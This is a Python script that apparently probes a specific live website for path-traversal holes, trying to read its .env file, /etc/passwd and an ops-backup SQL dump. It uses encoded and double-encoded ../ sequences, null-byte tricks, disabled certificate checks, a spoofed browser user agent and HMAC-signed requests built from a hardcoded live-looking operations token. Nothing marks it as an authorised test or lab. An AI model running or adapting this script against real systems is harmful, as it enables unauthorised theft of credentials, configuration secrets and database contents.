import json, ssl, time, urllib.request, urllib.error, hmac, hashlib, base64, uuid

CTX = ssl.create_default_context(); CTX.check_hostname=False; CTX.verify_mode=ssl.CERT_NONE
UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36"
TOK = "rg_ops_live_e2995b9f80e25adc2a9a3b3c"

def raw_get(url, headers=None, timeout=25):
    h = {"User-Agent": UA}
    if headers: h.update(headers)
    req = urllib.request.Request(url, method="GET", headers=h)
    try:
        r = urllib.request.urlopen(req, timeout=timeout, context=CTX); b = r.read(400)
        return r.status, r.headers.get('content-type',''), r.headers.get('content-length',''), b
    except urllib.error.HTTPError as e:
        try: b = e.read(400)
        except Exception: b = b""
        return e.code, e.headers.get('content-type',''), e.headers.get('content-length',''), b
    except Exception as e:
        return 0, '', '', repr(e).encode()

def sig(method, path, ts, tok=TOK):
    canon = "%s\n%s\n%s" % (method, path.split('?')[0], ts)
    return hmac.new(tok.encode(), canon.encode(), hashlib.sha256).hexdigest()

B = "https://richguyone.com"
print("IP:", raw_get("https://api.ipify.org")[3][:40], flush=True)
tests = [
    "/",
    "/.env",
    "/api/avatar?u=admin&v=1",
    "/api/avatar?u=test&v=1",
    "/api/avatar?u=..%2f..%2f.env&v=1",
    "/api/avatar?u=%2e%2e%2f%2e%2e%2f.env&v=1",
    "/api/avatar?u=/etc/passwd&v=1",
    "/api/avatar?u=../../../.env&v=1",
    "/api/avatar?u=.env&v=1",
    "/api/tickets/image?id=..%2F..%2F.env",
    "/api/tickets/image?id=1",
    "/api/tickets/public/image?id=..%2F..%2F.env&ticketNo=x&key=x",
    "/api/tickets/public/image?id=1&ticketNo=x&key=x",
]
for p in tests:
    s, ct, cl, b = raw_get(B + p)
    print("REQ", p, "->", s, ct, cl, b[:160].replace(b'\n', b' '), flush=True)

# signed ops-backup traversal variants
for p in ["/ops-backup/portal-dump.sql", "/ops-backup/..%2f..%2f.env", "/ops-backup/%2e%2e%2f%2e%2e%2f.env",
          "/ops-backup/..%252f..%252f.env", "/ops-backup/portal-dump.sql%00.txt"]:
    ts = str(int(time.time()))
    hd = {"X-Ops-Token": TOK, "X-Ops-Timestamp": ts, "X-Ops-Signature": sig("GET", p, ts)}
    s, ct, cl, b = raw_get(B + p, hd)
    print("OPS", p, "->", s, ct, cl, b[:160].replace(b'\n', b' '), flush=True)

out = "trav done " + time.strftime("%H:%M:%S")
print(out, flush=True)
